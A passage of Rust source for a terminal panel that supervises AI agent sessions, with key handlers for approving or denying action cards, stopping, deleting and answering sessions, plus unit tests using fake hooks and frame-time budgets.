                    hub.blocks = hooks.output_blocks(&id);
                    hub.output_id = Some(id);
                }
                None => note = Some(crate::text::no_agent()),
            }
        }
        Key::Char('/') if hub.screen == crate::hub::HubScreen::Roster => {
            hub.filtering = true;
        }
        Key::Char('/') => {}
        Key::Char('r') => match hub.selected(&snapshot) {
            Some(row) if crate::hub::can_revive(row.state) => {
                let id = row.id.clone();
                note = Some(hooks.revive_session(&id));
            }
            Some(row) => note = Some(crate::hub::revive_refusal(row.state).to_string()),
            None => note = Some(crate::text::no_agent()),
        },
        Key::Stop => match hub.selected(&snapshot) {
            Some(row) if crate::hub::can_stop(row.state) => {
                let id = row.id.clone();
                hub.confirm_stop = Some(id.clone());
                note = Some(crate::text::confirm_stop(&id));
            }
            Some(row) => note = Some(crate::hub::stop_refusal(row.state).to_string()),
            None => note = Some(crate::text::no_agent()),
        },
        Key::Remove => match hub.selected(&snapshot) {
            // Deleting a running agent is allowed: the supervisor cancels the
            // turn before it drops the rows, so the refusal a stop has for a
            // settled row has no counterpart here.
            Some(row) => {
                let id = row.id.clone();
                hub.confirm_delete = Some(id.clone());
                note = Some(crate::hub::delete_question(&id));
            }
            None => note = Some(crate::text::no_agent()),
        },
        Key::Help => note = Some(crate::text::hub_help()),
        _ => {}
    }

    if !close {
        panel.hub = Some(hub);
    }
    if let Some(text) = note {
        say(panel, &text);
    }
}

/// INPUT's keys (§3).
fn input_key<H: AppHooks>(key: Key, panel: &mut Panel, hooks: &mut H) {
    match key {
        Key::Char(ch) => panel.insert_char(ch),
        Key::Left => panel.move_cursor(-1),
        Key::Right => panel.move_cursor(1),
        Key::Home => panel.jump_cursor(false),
        Key::End => panel.jump_cursor(true),
        Key::Backspace => panel.backspace(),
        Key::Delete => panel.delete_forward(),
        Key::KillToStart => panel.kill_to_start(),
        Key::KillWord => panel.kill_word(),
        Key::Up => {
            if panel.draft.is_empty() {
                panel.scroll_chat(1);
            }
        }
        Key::Down => {
            if panel.draft.is_empty() {
                panel.scroll_chat(-1);
            }
        }
        Key::PageUp => {
            if panel.draft.is_empty() {
                panel.scroll_chat(10);
            }
        }
        Key::PageDown => {
            if panel.draft.is_empty() {
                panel.scroll_chat(-10);
            }
        }
        // A `?` in a message is a question mark, not a request for help.
        Key::Help => {
            if panel.draft.is_empty() {
                panel.help = true;
            } else {
                panel.insert_char('?');
            }
        }
        Key::Submit => {
            // A blank Enter never reaches the supervisor; it only tidies the
            // composer, because whitespace is not a message.
            if panel.draft.trim().is_empty() {
                let _ = panel.take_draft();
            } else {
                // Nothing has happened yet: the draft is the first task, not a
                // reply to a supervisor that has not spoken.
                let cold = !panel.has_conversation();
                let outcome = if cold {
                    hooks.new_task(&panel.draft)
                } else {
                    hooks.submit(&panel.draft)
                };
                // The person's own line is the shell's to record: it keeps the
                // dialogue the planner reads, so echoing it here as well showed
                // the same sentence twice as soon as the next snapshot merged
                // both copies. Re-reading the snapshot is what makes the line
                // appear at once instead of on the next slow tick.
                //
                // The draft is consumed only after the shell has taken it: a
                // refused line (a planner round still in flight, a guard
                // block) stays in the composer, so the person can send it
                // again instead of retyping it — and a refusal is never
                // painted in the success style, because the snapshot has no
                // such message.
                panel.apply_snapshot(hooks.snapshot());
                match outcome {
                    Submission::Accepted(reply) => {
                        let _ = panel.take_draft();
                        say(panel, &reply);
                        panel.follow_chat();
                    }
                    Submission::Rejected(notice) => {
                        // An empty notice means the shell already said why in
                        // CHAT (a durable note), so there is nothing to add —
                        // and clearing the hint here would erase an unrelated
                        // line the person is still reading.
                        if !notice.is_empty() {
                            say(panel, &notice);
                        }
                    }
                }
            }
        }
        // `[` and `]` are ordinary characters here.
        Key::PrevCard => panel.insert_char('['),
        Key::NextCard => panel.insert_char(']'),
        // Everything else types its own character.
        other => {
            if let Some(ch) = text_of(other) {
                panel.insert_char(ch);
            }
        }
    }
}

/// The character a bare letter key contributes when the pane has no command
/// for it.
fn text_of(key: Key) -> Option<char> {
    Some(match key {
        Key::Approve => 'y',
        Key::Deny => 'n',
        Key::Undo => 'u',
        Key::Stop => 'x',
        Key::Answer => 'a',
        Key::Remove => 'd',
        _ => return None,
    })
}

/// CHAT's keys (§3).
fn chat_key<H: AppHooks>(key: Key, panel: &mut Panel, hooks: &mut H) {
    match key {
        Key::Up | Key::Char('k') => panel.scroll_chat(1),
        Key::Down | Key::Char('j') => panel.scroll_chat(-1),
        Key::PageUp => panel.scroll_chat(10),
        Key::PageDown => panel.scroll_chat(-10),
        Key::End | Key::Char('G') => panel.follow_chat(),
        Key::PrevCard => panel.step_card(-1),
        Key::NextCard => panel.step_card(1),
        Key::Approve | Key::Deny => {
            let Some(card) = panel.selected_card() else {
                say(panel, &crate::text::no_card_selected());
                return;
            };
            // `y`/`n` must never decide a card the person cannot see. The
            // selection can point at a card that a hand scroll pushed off
            // screen; approving it blind would answer a question that was never
            // read. Bring it into view instead and say so, so the second press
            // decides what is now on screen.
            if panel.card_hidden {
                panel.card_pin = true;
                panel.free_scroll = false;
                say(panel, &crate::text::card_out_of_view());
                return;
            }
            let id = card.id.clone();
            let reply = hooks.decide(&id, key == Key::Approve);
            panel.reanchor();
            // A decision can select an older pending card while the shell
            // appends the result at the timeline's end. Keep that new result
            // visible instead of letting the old card's pin hide it.
            panel.follow_chat();
            say(panel, &reply);
        }
        Key::Submit => {
            let Some(card) = panel.selected_card() else {
                say(panel, &crate::text::no_card_selected());
                return;
            };
            let id = card.id.clone();
            match hooks.open_detail(&id) {
                Some(detail) => {
                    panel.detail = Some(detail);
                    panel.detail_scroll = 0;
                }
                // A silent Enter reads as a broken key: say why nothing opened.
                None => say(panel, &crate::text::no_detail(&id)),
            }
        }
        Key::Undo => say(panel, &crate::text::undo_only_side()),
        Key::Stop => say(panel, &crate::text::stop_only_side()),
        Key::Remove => say(panel, &crate::text::delete_only_side()),
        Key::Help => panel.help = true,
        // A printable character pulls the keyboard back to INPUT and types
        // there, so typing never dead-ends in a scrollable pane. The action
        // keys above are matched first, which is what keeps `y`/`n`/`u`/`x`
        // out of the draft when they mean something here.
        Key::Char(ch) => {
            panel.focus = Focus::Input;
            panel.insert_char(ch);
        }
        _ => {}
    }
}

/// SIDE's keys (§3).
fn side_key<H: AppHooks>(key: Key, panel: &mut Panel, hooks: &mut H) {
    // An open answer composer is answered first: Enter sends it, Esc closes
    // it, anything else keeps typing into it. The composer owns the keyboard
    // for as long as it is open, which is what keeps a later `a` on another
    // row from repointing the answer mid-sentence.
    if let Some(armed) = panel.answering.clone() {
        match key {
            Key::Submit => {
                let draft = panel.take_draft();
                panel.answering = None;
                match draft {
                    Some(text) => {
                        let reply = hooks.answer_session(&armed, &text);
                        say(panel, &reply);
                    }
                    None => say(panel, &crate::text::empty_answer(&armed)),
                }
                return;
            }
            Key::Cancel => {
                panel.answering = None;
                return;
            }
            Key::Close => return,
            _ => {
                // Typing, backspace, motion: the composer is an INPUT editor
                // parked on the SIDE focus.
                panel.insert_or_edit(key);
                return;
            }
        }
    }
    // An armed stop is answered first: `x` confirms, anything else disarms.
    if let Some(armed) = panel.confirm_stop.clone() {
        if key == Key::Stop {
            let reply = hooks.stop_session(&armed);
            panel.confirm_stop = None;
            say(panel, &reply);
            return;
        }
        panel.confirm_stop = None;
        if key == Key::Cancel {
            return;
        }
    }
    // The unschedule confirmation follows the same rule, and is checked
    // separately so a stop can never be confirmed by a schedule row.
    if let Some(armed) = panel.confirm_unschedule.clone() {
        if key == Key::Stop {
            let reply = hooks.unschedule(&armed);
            panel.confirm_unschedule = None;
            say(panel, &reply);
            return;
        }
        panel.confirm_unschedule = None;
        if key == Key::Cancel {
            return;
        }
    }
    // A hard delete is answered by `d` and nothing else: `x` confirms a stop,
    // which is a different promise (the session comes back with a resume), so
    // arming one must never let the other fire.
    if let Some(armed) = panel.confirm_delete.clone() {
        if key == Key::Remove {
            let reply = hooks.delete_session(&armed);
            panel.confirm_delete = None;
            say(panel, &reply);
            return;
        }
        panel.confirm_delete = None;
        if key == Key::Cancel {
            return;
        }
    }
    match key {
        Key::Up | Key::Char('k') => panel.step_side(-1),
        Key::Down | Key::Char('j') => panel.step_side(1),
        Key::PageUp => panel.step_side_section(-1),
        Key::PageDown => panel.step_side_section(1),
        Key::Undo => {
            let Some(item) = panel.selected_side() else {
                say(panel, &crate::text::no_side_row());
                return;
            };
            if item.section != Section::Auto {
                say(panel, &crate::text::undo_only_auto());
                return;
            }
            let id = item.id.clone();
            // The 60 s window is the panel's to enforce: the row is the only
            // place that knows how long ago it appeared, and the hook would
            // otherwise have to re-derive it from a string clock. A refusal
            // here never reaches the supervisor.
            //
            // Only a verdict can be undone: a scheduled task has not decided
            // anything yet, so `u` on it would be a key with no meaning.
            let undoable = panel.snapshot.auto.iter().any(|row| match row {
                AutoRow::Verdict(entry) => entry.id == id && entry.undoable,
                _ => false,
            });
            if !undoable {
                say(panel, &crate::text::undo_expired());
                return;
            }
            let reply = hooks.undo_auto(&id);
            say(panel, &reply);
        }
        Key::Stop => {
            let Some(item) = panel.selected_side() else {
                say(panel, &crate::text::no_side_row());
                return;
            };
            // A scheduled task is removed by `x` too: it is the one row whose
            // whole purpose is to run later, so stopping it is the action its
            // selection implies. A session is the other.
            if item.section == Section::Auto {
                let id = item.id.clone();
                let scheduled = panel
                    .snapshot
                    .auto
                    .iter()
                    .any(|row| matches!(row, AutoRow::Schedule(timer) if timer.id == id));
                if !scheduled {
                    say(panel, &crate::text::stop_only_schedule_or_session());
                    return;
                }
                panel.confirm_unschedule = Some(id.clone());
                say(panel, &crate::text::confirm_unschedule(&id));
                return;
            }
            if item.section != Section::Sessions {
                say(panel, &crate::text::stop_only_sessions());
                return;
            }
            let id = item.id.clone();
            let idle = panel
                .snapshot
                .sessions
                .iter()
                .any(|row| row.id == id && row.state == SessionState::Idle);
            if idle {
                say(panel, &crate::text::idle_nothing_to_stop(&id));
                return;
            }
            panel.confirm_stop = Some(id.clone());
            say(panel, &crate::text::confirm_stop(&id));
        }
        // `d` removes a session for good, and only a SESSIONS row can be one.
        // An AGENDA row is a ticket in the agenda, not a session object; a
        // timer is scheduled work; a verdict already happened. None of those
        // has a session to delete, so each says why instead of arming a
        // confirmation that could only fail later.
        Key::Remove => {
            let Some(item) = panel.selected_side() else {
                say(panel, &crate::text::no_side_row());
                return;
            };
            if item.section != Section::Sessions {
                say(panel, &crate::text::delete_only_sessions());
                return;
            }
            let id = item.id.clone();
            // A deleted session cannot be resumed, so the row says that once
            // before arming: the second press is the person agreeing to lose
            // it, not discovering it.
            panel.confirm_delete = Some(id.clone());
            say(panel, &crate::hub::delete_question(&id));
        }
        Key::Submit => {
            let Some(item) = panel.selected_side() else {
                say(panel, &crate::text::no_side_row());
                return;
            };
            let id = item.id.clone();
            // AUTO rows open a detail block too: a scheduled task and a past
            // verdict are both one line on the column, and the overlay is the
            // only place the full task text and the decision's circumstances
            // are readable. The data is already in the snapshot, so this is a
            // projection, not another read.
            if item.section == Section::Auto {
                let detail = panel.snapshot.auto.iter().find_map(|row| match row {
                    AutoRow::Schedule(row) if row.id == id => {
                        Some(crate::text::schedule_detail(row))
                    }
                    AutoRow::Verdict(entry) if entry.id == id => {
                        Some(crate::text::verdict_detail(entry))
                    }
                    _ => None,
                });
                match detail {
                    Some(detail) => {
                        panel.detail = Some(detail);
                        panel.detail_scroll = 0;
                    }
                    None => say(panel, &crate::text::no_detail(&id)),
                }
                return;
            }
            // An agent row opens the Agent Hub's full-screen detail: the small
            // overlay cannot show a worker's live output, and the hub is where
            // the same row is read in full (`docs/agent-hub-reference.md`).
            // A SESSIONS row is already a session label; an AGENDA row is a
            // ticket id whose `session` column names the agent working it.
            // Every other section keeps the overlay.
            let agent = match item.section {
                Section::Sessions => panel.snapshot.sessions.iter().any(|row| row.id == id),
                Section::Agenda => panel
                    .snapshot
                    .agenda
                    .iter()
                    .any(|row| row.id == id && !row.session.is_empty()),
                _ => false,
            };
            if agent {
                let mut hub = crate::hub::Hub::open(&panel.snapshot, Some(&id));
                hub.screen = crate::hub::HubScreen::Detail;
                hub.output = hub
                    .selected
                    .as_deref()
                    .map(|session| hooks.output_tail(session))
                    .unwrap_or_default();
                hub.blocks = hub
                    .selected
                    .as_deref()
                    .map(|session| hooks.output_blocks(session))
                    .unwrap_or_default();
                hub.output_id = hub.selected.clone();
                panel.hub = Some(hub);
                return;
            }
            match hooks.open_detail(&id) {
                Some(detail) => {
                    panel.detail = Some(detail);
                    panel.detail_scroll = 0;
                }
                None => say(panel, &crate::text::no_detail(&id)),
            }
        }
        // `r` clears one old AUTO verdict row — not the 60 s `u` undo, which
        // takes the decision back. Every other row has nothing to clear.
        Key::Char('r') => {
            let Some(item) = panel.selected_side() else {
                say(panel, &crate::text::no_side_row());
                return;
            };
            if item.section != Section::Auto {
                say(panel, &crate::text::clear_only_verdicts());
                return;
            }
            let id = item.id.clone();
            let verdict = panel.snapshot.auto.iter().any(|row| match row {
                AutoRow::Verdict(entry) => entry.id == id,
                _ => false,
            });
            if !verdict {
                say(panel, &crate::text::clear_only_verdicts());
                return;
            }
            let reply = hooks.clear_verdict(&id);
            say(panel, &reply);
        }
        Key::Approve | Key::Deny => say(panel, &crate::text::approvals_live_in_chat()),
        Key::Answer => {
            // `a` means two different acts, decided by the row the person is
            // on: a `◆ 等回答` session is answered (composer opens), a
            // `◆ 待验收` session's finished work is accepted. Any other row
            // has no answer to give, and says so instead of opening a
            // composer that could only be refused later.
            let Some(item) = panel.selected_side() else {
                say(panel, &crate::text::no_side_row());
                return;
            };
            if item.section != Section::Sessions {
                say(panel, &crate::text::answer_only_sessions());
                return;
            }
            let id = item.id.clone();
            let state = panel
                .snapshot
                .sessions
                .iter()
                .find(|row| row.id == id)
                .map(|row| row.state);
            match state {
                Some(SessionState::Answer) => {
                    panel.answering = Some(id.clone());
                    panel.draft.clear();
                    panel.cursor = 0;
                    // Focus stays on SIDE: the answering block at the top of
                    // this handler owns every key while the composer is open
                    // and forwards typing to the draft, so Enter can never be
                    // mistaken for an ordinary conversation submit.
                    say(panel, &crate::text::answering_prompt(&id));
                }
                Some(SessionState::Review) => {
                    // Accepting finished work is the one press that ends the
                    // ticket, so the line names the work and how many criteria
                    // were promised: "accept the job" without saying what is
                    // being accepted is what left the board silent. The shell's
                    // own confirmation is spoken first, then this line, because
                    // a durable note in CHAT is not on screen while the panel
                    // owns it — and a cleared hint would say nothing at all.
                    let row = panel.snapshot.sessions.iter().find(|row| row.id == id);
                    let work = match row.map(|row| row.task.trim()).filter(|t| !t.is_empty()) {
                        Some(task) => format!("{id} · {task}"),
                        None => id.clone(),
                    };
                    let promise = match hooks.review_criteria(&id) {
                        Some(count) => crate::text::accept_criteria(&work, count),
                        None => crate::text::accept_criteria_unknown(&work),
                    };
                    let reply = hooks.accept_session(&id);
                    // A refusal is the more important line: it says the work
                    // was not accepted, and dropping it for the criteria count
                    // would report an acceptance that did not happen. The shell
                    // prefixes every refusal with `▲`.
                    let refused = reply.trim_start().starts_with('▲');
                    say(panel, &reply);
                    if !refused {
                        say(panel, &promise);
                    }
                }
                _ => say(panel, &crate::text::answer_needs_wait_row(&id)),
            }
        }
        Key::Help => panel.help = true,
        Key::PrevCard | Key::NextCard => {
            // `[`/`]` are text here: pull the keyboard back to INPUT.
            panel.focus = Focus::Input;
            panel.insert_char(if key == Key::PrevCard { '[' } else { ']' });
        }
        Key::Char(ch) => {
            panel.focus = Focus::Input;
            panel.insert_char(ch);
        }
        _ => {}
    }
}

/// What one key means for the loop.
enum Outcome {
    /// Keep going.
    Continue,
    /// Leave the panel.
    Close,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::state::{
        AgendaItem, AgendaState, AutoEntry, AutoHeading, AutoRow, CardKind, CardState,
        DecisionCard, Header, ScheduleKind, ScheduleRow, SessionRow, SessionState, TimelineItem,
        Who,
    };
    use crate::view::layout;

    const W: u16 = 120;
    const H: u16 = 30;

    /// F7.14: one key press must reach a finished frame in under 16 ms.
    ///
    /// The measurement covers the panel's own work — layout, paint into the
    /// cell grid, diff against the previous frame — which is the part a key
    /// waits for. The write itself is a sink here; the real terminal write is
    /// byte-for-byte what the diff carries, so its cost is the I/O budget,
    /// not a redraw budget.
    ///
    /// The bound is generous on purpose (a busy CI box must not flake), while
    /// still catching the regression it exists for: a whole-frame re-render
    /// per key was measured an order of magnitude over the line.
    #[test]
    fn a_key_press_paints_and_diffs_inside_the_frame_budget() {
        pin_locale();
        let mut hooks = long_chat();
        let mut panel = start(&mut hooks);
        let palette = Palette::default();
        let mut screen = Screen::new(W, H);
        let mut shown = Screen::new(W, H);
        let mut out: Vec<u8> = Vec::new();
        let mut motion = Motion::default();
        let started = Instant::now();

        // One first frame to establish the baseline, then the worst ordinary
        // key: a chat scroll repaints the whole column through the diff path.
        repaint(
            &panel,
            &palette,
            &mut screen,
            &mut shown,
            &mut out,
            &mut motion,
            started,
        )
        .expect("first frame");
        let before = out.len();
        press(Key::PageUp, &mut panel, &mut hooks);
        repaint(
            &panel,
            &palette,
            &mut screen,
            &mut shown,
            &mut out,
            &mut motion,
            started,
        )
        .expect("scroll frame");

        let elapsed = started.elapsed();
        assert!(out.len() > before, "the scroll frame wrote a diff");
        assert!(
            elapsed < Duration::from_millis(16),
            "key-to-frame took {elapsed:?}, the budget is 16 ms"
        );
    }

    /// F7.14: opening the panel (first frame, full render) must stay under
    /// 50 ms. `start`+`refresh`+`render_full` is what Shift+Tab pays before
    /// the first picture lands.
    #[test]
    fn the_first_frame_is_a_full_render_inside_the_open_budget() {
        pin_locale();
        let mut hooks = long_chat();
        let panel = start(&mut hooks);
        let palette = Palette::default();
        let started = Instant::now();

        let mut screen = Screen::new(W, H);
        crate::view::draw(&panel, &palette, &mut screen);
        let full = screen.render_full();
        let bytes = full.bytes.len();
        assert!(bytes > 0, "a full render must carry the picture");

        let elapsed = started.elapsed();
        assert!(
            elapsed < Duration::from_millis(50),
            "opening the panel took {elapsed:?}, the budget is 50 ms"
        );
    }

    /// The clock the loop stamps onto appended lines reads the local
    /// timezone, the same clock the snapshot rows carry (F7.11).
    #[test]
    fn the_loop_clock_reads_local_time() {
        // Two independent formatters, one assertion: the loop clock and the
        // view formatter must produce the same string for the same instant,
        // whatever the machine's UTC offset is.
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        let direct = chrono::DateTime::from_timestamp(now as i64, 0)
            .unwrap()
            .with_timezone(&chrono::Local)
            .format("%H:%M")
            .to_string();
        assert_eq!(clock(), direct);
        assert_eq!(crate::view::clock_at_secs(now), direct);
    }

    #[derive(Default)]
    struct FakeHooks {
        snapshot: Snapshot,
        submitted: Vec<String>,
        new_tasks: Vec<String>,
        decided: Vec<(String, bool)>,
        undone: Vec<String>,
        unscheduled: Vec<String>,
        stopped: Vec<String>,
        deleted: Vec<String>,
        revived: Vec<String>,
        answered: Vec<(String, String)>,
        accepted: Vec<String>,
        cleared: Vec<String>,
        criteria: Option<usize>,
        output: Vec<String>,
        blocks: Vec<aish_core::OutputBlock>,
        detail: Option<Detail>,
        /// When set, `submit`/`new_task` refuse the line, as a planner round
        /// already in flight does.
        refuse: Option<&'static str>,
    }

    impl AppHooks for FakeHooks {
        fn snapshot(&self) -> Snapshot {
            self.snapshot.clone()
        }
        fn submit(&mut self, text: &str) -> Submission {
            if let Some(notice) = self.refuse {
                return Submission::Rejected(notice.to_string());
            }
            self.submitted.push(text.to_string());
            Submission::Accepted(format!("✓ 收到 {text}"))
        }
        fn new_task(&mut self, text: &str) -> Submission {
            if let Some(notice) = self.refuse {
                return Submission::Rejected(notice.to_string());
            }
            self.new_tasks.push(text.to_string());
            Submission::Accepted(format!("→ 已排入 {text}"))
        }
        fn decide(&mut self, card: &str, approve: bool) -> String {
            self.decided.push((card.to_string(), approve));
            if approve {
                "✓ 已批准".to_string()
            } else {
                "✗ 已拒绝".to_string()
            }
        }
        fn undo_auto(&mut self, id: &str) -> String {
            self.undone.push(id.to_string());
            format!("↶ 已撤销 {id}")
        }
        fn unschedule(&mut self, id: &str) -> String {
            self.unscheduled.push(id.to_string());
            format!("✓ 已取消 {id}")
        }
        fn stop_session(&mut self, id: &str) -> String {
            self.stopped.push(id.to_string());
            format!("■ 已停止 {id}")
        }
        fn delete_session(&mut self, id: &str) -> String {
            self.deleted.push(id.to_string());
            format!("␡ 已永久删除 {id}")
        }
        fn revive_session(&mut self, id: &str) -> String {
            self.revived.push(id.to_string());
            format!("▶ 已恢复 {id}")
        }
        fn answer_session(&mut self, id: &str, text: &str) -> String {
            self.answered.push((id.to_string(), text.to_string()));
            format!("✉ 已作答 {id}")
        }
        fn accept_session(&mut self, id: &str) -> String {
            self.accepted.push(id.to_string());
            format!("✓ 已接受 {id}")
        }
        fn review_criteria(&self, _id: &str) -> Option<usize> {
            self.criteria
        }
        fn clear_verdict(&mut self, id: &str) -> String {
            self.cleared.push(id.to_string());
            format!("⌫ 已清除 {id}")
        }
        fn output_tail(&self, _id: &str) -> Vec<String> {
            self.output.clone()
        }
        fn output_blocks(&self, _id: &str) -> Vec<aish_core::OutputBlock> {
            self.blocks.clone()
        }
        fn open_detail(&self, _id: &str) -> Option<Detail> {
            self.detail.clone()
        }
    }

    fn card(id: &str, state: CardState) -> TimelineItem {
        TimelineItem::Card(DecisionCard {
            id: id.to_string(),
            kind: CardKind::DangerousTool,
            ticket: "s2".to_string(),
            risk: "HIGH".to_string(),
            what: format!("action {id}"),
            why: "why".to_string(),
            state,
            at: "14:05".to_string(),
        })
    }

    fn busy() -> FakeHooks {
        FakeHooks {
            snapshot: Snapshot {
                header: Header {
                    sessions_max: 4,
                    ..Header::default()
                },
                timeline: vec![
                    TimelineItem::Message {
                        who: Who::You,
                        text: "rotate the token".to_string(),
                        at: "14:04".to_string(),
                    },
                    card("d1", CardState::Pending),
                    card("d2", CardState::Pending),
                ],
                sessions: vec![SessionRow {
                    id: "s1".to_string(),
                    backend: "aish".to_string(),
                    task: "① backup".to_string(),
                    state: SessionState::Running,
                    ctx_percent: 0.4,
                    tools: Vec::new(),
                    tool: "read_file".to_string(),
                    idle: String::new(),
                }],
                watch: Vec::new(),
                auto: Vec::new(),
                agenda: Vec::new(),
                agenda_hidden: 0,
            },
            ..FakeHooks::default()
        }
    }

    /// Enter the panel with `hooks`' snapshot applied.
    /// Pin the panel's language for this thread.
    ///
    /// The key handlers now print translated lines, so a test that asserted on
    /// the Chinese wording would pass on a Chinese desktop and fail on CI.
    /// One `set_locale` per thread: the manager is thread-local, and re-parsing
    /// six YAML files per key press would dominate the suite's runtime.
    fn pin_locale() {
        thread_local! {
            static PINNED: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
        }
        PINNED.with(|pinned| {
            if !pinned.replace(true) {
                aish_i18n::set_locale("zh-CN");
            }
        });
    }

    fn start(hooks: &mut FakeHooks) -> Panel {
        let mut panel = Panel::default();
        panel.apply_snapshot(hooks.snapshot());
        refresh(&mut panel, W, H);
        panel
    }

    /// A snapshot with enough CHAT rows to scroll: 200 one-line messages.
    fn long_chat() -> FakeHooks {
        let mut hooks = busy();
        hooks.snapshot.timeline = (0..200)
            .map(|index| TimelineItem::Message {
                who: Who::Sup,
                text: format!("line {index}"),
                at: "14:04".to_string(),
            })
            .collect();
        hooks
    }

    fn press(key: Key, panel: &mut Panel, hooks: &mut FakeHooks) -> Outcome {
        pin_locale();
        apply_key(key, panel, hooks, W, H)
    }

    /// Type a whole string into the draft, one key at a time.
    fn type_str(text: &str, panel: &mut Panel, hooks: &mut FakeHooks) {
        for ch in text.chars() {
            press(Key::Char(ch), panel, hooks);
        }
    }

    #[test]
    fn ctrl_c_closes_from_any_pane() {
        let ctrl = KeyEvent::new(KeyCode::Char('c'), KeyModifiers::CONTROL);
        assert_eq!(Key::from_key_event(ctrl), Key::Close);
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        for focus in Focus::ALL {
            panel.focus = focus;
            assert!(
                matches!(press(Key::Close, &mut panel, &mut hooks), Outcome::Close),
                "Ctrl+C must close from {focus:?}"
            );
        }
    }

    #[test]
    fn tab_cycles_the_three_panes_and_shift_tab_reverses() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        assert_eq!(panel.focus, Focus::Input);
        for expected in [Focus::Chat, Focus::Side, Focus::Input] {
            press(Key::Next, &mut panel, &mut hooks);
            assert_eq!(panel.focus, expected);
        }
        for expected in [Focus::Side, Focus::Chat, Focus::Input] {
            press(Key::Previous, &mut panel, &mut hooks);
            assert_eq!(panel.focus, expected);
        }
    }

    #[test]
    fn the_shift_tab_event_is_the_previous_key() {
        let back = KeyEvent::new(KeyCode::Tab, KeyModifiers::SHIFT);
        assert_eq!(Key::from_key_event(back), Key::Previous);
        let back_tab = KeyEvent::new(KeyCode::BackTab, KeyModifiers::NONE);
        assert_eq!(Key::from_key_event(back_tab), Key::Previous);
    }

    #[test]
    fn esc_returns_to_input_from_every_pane() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        for focus in [Focus::Chat, Focus::Side] {
            panel.focus = focus;
            press(Key::Cancel, &mut panel, &mut hooks);
            assert_eq!(panel.focus, Focus::Input);
        }
    }

    #[test]
    fn typing_in_input_edits_the_draft() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        type_str("héllo", &mut panel, &mut hooks);
        assert_eq!(panel.draft, "héllo");
        assert_eq!(panel.cursor, 5);
        press(Key::Left, &mut panel, &mut hooks);
        press(Key::Backspace, &mut panel, &mut hooks);
        assert_eq!(panel.draft, "hélo");
    }

    #[test]
    fn the_first_message_starts_a_task_and_the_next_one_talks() {
        let mut hooks = FakeHooks::default();
        let mut panel = start(&mut hooks);
        type_str("write the docs", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(hooks.new_tasks, vec!["write the docs".to_string()]);
        assert!(hooks.submitted.is_empty(), "a cold timeline starts work");

        // The shell records the person's line in the dialogue the planner
        // reads, so the panel re-reads the snapshot instead of echoing it. A
        // fake shell that does not post it therefore leaves the timeline cold,
        // and the next draft is still a task — which is the honest behaviour:
        // the panel must not invent a conversation the shell does not have.
        type_str("and the README", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(
            hooks.new_tasks,
            vec!["write the docs".to_string(), "and the README".to_string()]
        );
        assert!(hooks.submitted.is_empty());
    }

    /// Once the shell has posted a line, the next draft is a reply rather than
    /// a new task.
    #[test]
    fn a_warm_timeline_makes_the_next_draft_a_reply() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        type_str("and the README", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(hooks.submitted, vec!["and the README".to_string()]);
        assert!(hooks.new_tasks.is_empty(), "the board already has a task");
    }

    #[test]
    fn an_empty_draft_does_not_reach_the_supervisor() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(hooks.submitted.is_empty());
        assert!(panel.draft.is_empty(), "the composer stays ready");

        type_str("  ", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(hooks.submitted.is_empty(), "whitespace is not a message");
    }

    #[test]
    fn a_submitted_draft_consumes_the_composer_and_shows_the_reply() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        let before = panel.snapshot.timeline.len();
        type_str("rotate", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(hooks.submitted, vec!["rotate".to_string()]);
        assert!(panel.draft.is_empty());
        // The person's line belongs to the shell's dialogue, so the panel does
        // not add it: the fake shell posts nothing, and the timeline is
        // unchanged. The reply is the panel's own, so it is the hint.
        assert_eq!(panel.snapshot.timeline.len(), before);
        assert_eq!(panel.hint.as_deref(), Some("✓ 收到 rotate"));
    }

    /// A refused line is not sent, so the composer keeps it: the person can
    /// press Enter again once the planner round ends instead of retyping the
    /// message from memory.
    #[test]
    fn a_refused_draft_stays_in_the_composer() {
        let mut hooks = busy();
        hooks.refuse = Some("请等待当前回合完成");
        let mut panel = start(&mut hooks);
        type_str("rotate", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(hooks.submitted.is_empty(), "a refusal is not a send");
        assert_eq!(panel.draft, "rotate", "the draft survives the refusal");
        assert_eq!(panel.cursor, 6, "the cursor survives with it");
        // The refusal is the explanation, not a success line.
        assert_eq!(panel.hint.as_deref(), Some("请等待当前回合完成"));
    }

    /// A refused first message is still a task, not a reply: the cold timeline
    /// must not be warmed by a line that never reached the supervisor.
    #[test]
    fn a_refused_first_message_stays_a_task() {
        let mut hooks = FakeHooks {
            refuse: Some("请等待当前回合完成"),
            ..FakeHooks::default()
        };
        let mut panel = start(&mut hooks);
        type_str("write the docs", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert!(hooks.new_tasks.is_empty());
        assert_eq!(panel.draft, "write the docs");
    }

    /// A refusal with no explanation of its own (the shell already said it in
    /// CHAT) leaves the hint alone instead of painting an empty success line.
    #[test]
    fn a_silent_refusal_shows_no_hint() {
        let mut hooks = busy();
        hooks.refuse = Some("");
        let mut panel = start(&mut hooks);
        type_str("rotate", &mut panel, &mut hooks);
        press(Key::Submit, &mut panel, &mut hooks);
        assert_eq!(panel.draft, "rotate");
        assert!(panel.hint.is_none(), "no line was added: {:?}", panel.hint);
    }

    #[test]
    fn entering_chat_selects_the_oldest_pending_card() {
        let mut hooks = busy();
        let mut panel = start(&mut hooks);
        assert_eq!(panel.card_sel.as_deref(), Some("d1"));
        panel.card_sel = None;
        press(Key::Next, &mut panel, &mut hooks);
        assert_eq!(panel.focus, Focus::Chat);
